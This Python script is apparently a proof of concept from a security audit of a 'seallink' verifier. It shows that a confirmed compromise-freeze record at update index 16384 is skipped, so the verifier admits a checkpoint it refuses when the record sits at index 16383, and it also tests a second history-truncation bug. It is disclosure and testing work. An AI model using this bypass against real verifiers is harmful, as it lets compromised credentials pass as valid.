#!/usr/bin/env python3
"""
PoC for P2-S2-01 (NEW WHITE-BOX FINDING — Class I, HIGH [calibrated from BLOCKER]):
`_scan_confirmed_0x0b_breaks(..., at_height=...)` Silently Drops EVERY Confirmed `0x0b(role="log_seal")`
Compromise Freeze at Update Index >= 16,384 (`tools/seallink_verifier.py:4075-4141`, called unconditionally
by `_log_seal_freeze_for_issuer:10370` with `at_height = log_root_height`)!

Empirically demonstrates end-to-end through the public `Tier1Verifier.verify_log_checkpoint` API
with strict Draft 2020-12 validation of BOTH `seallink-log-checkpoint/1` AND `chainview.schema.json`:
  - Positive exploit: With 16,385 confirmed SIGHASH_ALL updates and a confirmed `0x0b(role="log_seal", h_c=100)`
    at index `16384` (default `max_history_steps = 16384`), `verify_log_checkpoint` returns **ADMIT**
    (completely bypassing the confirmed owner log freeze!).
  - Negative control: Moving the exact same confirmed `0x0b(role="log_seal", h_c=100)` one slot earlier
    to index `16383` causes `verify_log_checkpoint` to return **REFUSE (`CRED_ISSUER_CLOSED`)**!
  - Secondary bug (`resolve_name:3528-3559`): A post-`at_height` custody break at index `16384` followed
    by post-break `history_truncated = True` fails `stop-at-h_seg` (`NAME_HISTORY_UNAVAILABLE`).
"""
from __future__ import annotations

import json
from pathlib import Path
import sys

from jsonschema import Draft202012Validator
from referencing import Registry, Resource
from referencing.jsonschema import DRAFT202012

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv


def _validate_chainview_schema(cv_raw: dict) -> list[str]:
    resources = []
    for sp in list((ROOT / "schemas").glob("*.schema.json")) + list((ROOT / "conformance" / "schemas").glob("*.schema.json")):
        doc = json.loads(sp.read_text(encoding="utf-8"))
        resources.append((doc["$id"], Resource.from_contents(doc, default_specification=DRAFT202012)))
    cv_doc = json.loads((ROOT / "conformance" / "schemas" / "chainview.schema.json").read_text(encoding="utf-8"))
    val = Draft202012Validator(cv_doc, registry=Registry().with_resources(resources))
    return [e.message for e in val.iter_errors(cv_raw)]


def main() -> None:
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/Hex64", "zz", require_jsonschema=True) == "WIRE_MEMBER"

    gen = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
    # DEFAULT Tier1Verifier (default max_history_steps = 16384, strict Draft 2020-12 ON!)
    v = sv.Tier1Verifier(pinned_network="regtest", pinned_genesis=gen, enforce_schemas=True, require_jsonschema=True)
    assert v.max_history_steps == 16384

    pol1 = {"kind": "key", "pk": sl.compressed_pubkey(sl.sha256(b"p2-s2-01-p1"))}
    spk1, _ = sl.compile_script_policy(pol1)
    sk_cred = sl.sha256(b"p2-s2-01-cred-sk")
    pk_cred_x = sl.xonly_pubkey(sk_cred)

    # Log seal keys (disjoint from owner_policy & link.cred)
    sk_gen_seal = sl.sha256(b"p2-s2-01-gen-seal-sk")
    pk_gen_seal = sl.compressed_pubkey(sk_gen_seal)
    pol_gen_seal = {"kind": "key", "pk": pk_gen_seal}
    spk_gen_seal, _ = sl.compile_script_policy(pol_gen_seal)

    pol_next_seal = {"kind": "key", "pk": sl.compressed_pubkey(sl.sha256(b"p2-s2-01-next-seal-sk"))}
    spk_next_seal, _ = sl.compile_script_policy(pol_next_seal)

    sk_fund = sl.sha256(b"p2-s2-01-fund-sk")
    pk_fund = sl.compressed_pubkey(sk_fund)
    spk_fund, _ = sl.compile_script_policy({"kind": "key", "pk": pk_fund})

    name = "id/bank-log"
    bh98 = sl.sha256(b"p2-s2-01-b98").hex()
    bh99 = sl.sha256(b"p2-s2-01-b99").hex()
    bh100 = sl.sha256(b"p2-s2-01-b100").hex()
    bh105 = sl.sha256(b"p2-s2-01-b105").hex()
    bh106 = sl.sha256(b"p2-s2-01-b106").hex()
    now = 1700010000
    reg_txid = f"{0:064x}"
    iss_reg = {"txid": reg_txid, "vout": 0}
    iss_pin_full = {"name": name, "registration": iss_reg, "owner_policy": pol1, "role_policy": {"m": 1, "pks": [pk_cred_x]}}
    iss_pin_min = {"name": name, "registration": iss_reg}

    # Build a valid seq=1 0x14 LogCheckpoint confirmed at h=100 (log_root_height = 100!)
    fund_txid = sl.sha256(b"p2-s2-01-fund-tx").hex()
    gen_seal_txid = sl.sha256(b"p2-s2-01-gen-seal-tx").hex()
    cp1_txid = sl.sha256(b"p2-s2-01-cp1-tx").hex()
    genesis_seal_op = {"txid": gen_seal_txid, "vout": 0}
    genesis_seal = {"txid": gen_seal_txid, "vout": 0, "script_policy": pol_gen_seal}
    log_id = sl.compute_log_id("regtest", gen, "cred", name, iss_reg, genesis_seal_op)

    cp1_payload = {
        "type": "seallink-log-checkpoint/1",
        "network": "regtest",
        "genesis": gen,
        "role": "cred",
        "issuer": iss_pin_full,
        "log_id": log_id,
        "genesis_seal_outpoint": genesis_seal_op,
        "seq": 1,
        "prev_log_outpoint": genesis_seal_op,
        "terminal": False,
        "next_log_vout": 1,
        "next_log_policy": pol_next_seal,
        "batch_count": 0,
        "cumulative_entries_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
    }
    cp1_env = sl.sign_envelope(cp1_payload, [sk_cred], [pk_cred_x], 1)
    assert sv.validate_against_schema("schemas/log.schema.json#/$defs/LogCheckpoint", cp1_env, require_jsonschema=True) is None
    opret_14 = sl.encode_opreturn(0x14, sl.content_addr(cp1_env))

    txs_base = {
        fund_txid: {
            "confirmed_height": 98, "block_hash": bh98, "in_mempool": False, "version": 2,
            "outputs": {"0": {"script_pubkey_hex": spk_fund.hex(), "value_sat": 100000}},
        },
        gen_seal_txid: {
            "confirmed_height": 99, "block_hash": bh99, "in_mempool": False, "version": 2,
            "inputs": [sv.make_segwit_input(fund_txid, 0, witness_extra=[pk_fund], prevout_script_pubkey_hex=spk_fund.hex())],
            "outputs": {"0": {"script_pubkey_hex": spk_gen_seal.hex(), "value_sat": 10000, "spent_by_txid": cp1_txid}},
        },
        cp1_txid: {
            "confirmed_height": 100, "block_hash": bh100, "in_mempool": False, "version": 2,
            "inputs": [sv.make_segwit_input(gen_seal_txid, 0, witness_extra=[pk_gen_seal], prevout_script_pubkey_hex=spk_gen_seal.hex())],
            "outputs": {
                "0": {"script_pubkey_hex": opret_14.hex(), "value_sat": 0},
                "1": {"script_pubkey_hex": spk_next_seal.hex(), "value_sat": 10000},
            },
            "opreturns": [{"script_pubkey_hex": opret_14.hex(), "value_sat": 0, "vout": 0}],
        },
    }

    val_cred = sl.jcs_encode({"link": {"cred": pk_cred_x}})
    fu_spk_hex = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=name.encode(), rand=b"\x01" * 20, value=val_cred).hex()
    upd_spk_hex = sl.encode_name_output("NAME_UPDATE", spk1, name=name.encode(), value=val_cred).hex()

    # Build 16,385 confirmed SIGHASH_ALL-linked updates (indices 0..16384, NO custody break):
    #   updates[0] at h=100 (log_root_height=100), updates[1..16383] at h=105, updates[16384] at h=106.
    updates = [{
        "op": "NAME_FIRSTUPDATE",
        "txid": reg_txid,
        "vout": 0,
        "confirmed_height": 100,
        "block_hash": bh100,
        "owner_policy": pol1,
        "output_script_hex": fu_spk_hex,
        "firstupdate_self_funded": True,
    }]
    for i in range(1, 16385):
        updates.append({
            "op": "NAME_UPDATE",
            "txid": f"{i:064x}",
            "vout": 0,
            "confirmed_height": 106 if i == 16384 else 105,
            "block_hash": bh106 if i == 16384 else bh105,
            "owner_policy": pol1,
            "output_script_hex": upd_spk_hex,
            "prev_input": {
                "txid": f"{i - 1:064x}",
                "vout": 0,
                "witness_policy": pol1,
                "sighash_bytes": [0x01],
            },
        })
    assert len(updates) == 16385

    def _mk_0x0b_opret(prev_idx: int) -> str:
        brk = {
            "type": "seallink-credential-break/1",
            "genesis": gen,
            "issuer": iss_pin_min,
            "role": "log_seal",
            "h_c": 100,
            "name_input": {"txid": f"{prev_idx:064x}", "vout": 0},
        }
        return sl.encode_opreturn(0x0B, sl.signing_digest(brk).hex(), h_c=100).hex()

    def _mk_cv_dict(upd_list: list[dict], extra_name_fields: dict | None = None) -> dict:
        nrec = {"registration": iss_reg, "updates": upd_list}
        if extra_name_fields:
            nrec.update(extra_name_fields)
        return {
            "network": "regtest",
            "genesis": gen,
            "tip_height": 106,
            "tip_hash": bh106,
            "now": now,
            "clock_watermark": now - 10,
            "tip_header_time": now - 60,
            "tip_first_sight": now - 60,
            "in_ibd": False,
            "txindex": True,
            "node_reachable": True,
            "best_header_height": 106,
            "comparison_peers": [{"id": "peer1", "healthy": True, "height": 106, "hash_at_tip": bh106}],
            "observation_bracket": {
                "consistent": True,
                "start": {"height": 106, "hash": bh106, "now": now},
                "end": {"height": 106, "hash": bh106, "now": now},
            },
            "blocks": {bh98: 98, bh99: 99, bh100: 100, bh105: 105, bh106: 106},
            "names": {name: nrec},
            "txs": txs_base,
        }

    # =========================================================================
    # POSITIVE EXPLOIT (END-TO-END PUBLIC API):
    # Confirmed 0x0b(role="log_seal", h_c=100) at index 16384 is SILENTLY DROPPED
    # -> public verify_log_checkpoint returns ADMIT despite confirmed log freeze!
    # =========================================================================
    updates_exploit = list(updates)
    updates_exploit[16384] = {
        **updates[16384],
        "opreturns": [{"script_pubkey_hex": _mk_0x0b_opret(16383), "value_sat": 0, "vout": 1}],
    }
    cv_exp_raw = _mk_cv_dict(updates_exploit)
    # Validate ChainView strictly against Draft 2020-12 conformance/schemas/chainview.schema.json!
    cv_errs = _validate_chainview_schema(cv_exp_raw)
    assert not cv_errs, f"ChainView failed Draft 2020-12 schema: {cv_errs[:3]}"

    chain_exp = sv.ChainView(cv_exp_raw)
    res_exp = v.verify_log_checkpoint(cp1_env, cp1_txid, chain_exp, genesis_seal=genesis_seal)
    assert res_exp.verdict == "ADMIT", (
        f"Expected public verify_log_checkpoint fail-open ADMIT at idx=16384, got {res_exp}"
    )

    # =========================================================================
    # NEGATIVE CONTROL (END-TO-END PUBLIC API):
    # Identical confirmed 0x0b(role="log_seal", h_c=100) moved 1 slot earlier to
    # index 16383 (< scan_cap=16384) -> verify_log_checkpoint refuses CRED_ISSUER_CLOSED!
    # =========================================================================
    updates_ctrl = list(updates)
    updates_ctrl[16383] = {
        **updates[16383],
        "opreturns": [{"script_pubkey_hex": _mk_0x0b_opret(16382), "value_sat": 0, "vout": 1}],
    }
    chain_ctrl = sv.ChainView(_mk_cv_dict(updates_ctrl))
    res_ctrl = v.verify_log_checkpoint(cp1_env, cp1_txid, chain_ctrl, genesis_seal=genesis_seal)
    assert res_ctrl.verdict == "REFUSE" and res_ctrl.refusal_code == "CRED_ISSUER_CLOSED", (
        f"Negative control expected CRED_ISSUER_CLOSED at idx=16383, got {res_ctrl}"
    )

    # =========================================================================
    # SECONDARY BUG (resolve_name:3528-3559): Custody break at idx=16384 with
    # post-break history_truncated=True fails stop-at-h_seg -> NAME_HISTORY_UNAVAILABLE!
    # =========================================================================
    pol2 = {"kind": "key", "pk": sl.compressed_pubkey(sl.sha256(b"p2-s2-01-thief"))}
    spk2, _ = sl.compile_script_policy(pol2)
    upd_thief_hex = sl.encode_name_output("NAME_UPDATE", spk2, name=name.encode(), value=b"{}").hex()
    updates_brk = list(updates)
    updates_brk[16384] = {
        **updates[16384],
        "owner_policy": pol2,
        "output_script_hex": upd_thief_hex,
        "prev_input": {"txid": f"{16383:064x}", "vout": 0, "witness_policy": pol1, "sighash_bytes": [0x82]},
    }
    chain_brk = sv.ChainView(_mk_cv_dict(updates_brk, {"history_truncated": True, "first_error_height": 106}))
    assert v.resolve_name(name, chain_brk, expected_owner_policy=pol1, at_height=100) == (None, "NAME_HISTORY_UNAVAILABLE")

    print("PASS P2-S2-01 (NEW Class I, HIGH): Confirmed public verify_log_checkpoint returns ADMIT when confirmed 0x0b(role='log_seal') is at idx=16384 vs REFUSE CRED_ISSUER_CLOSED at idx=16383 (ChainView Draft 2020-12 validated).")


if __name__ == "__main__":
    main()
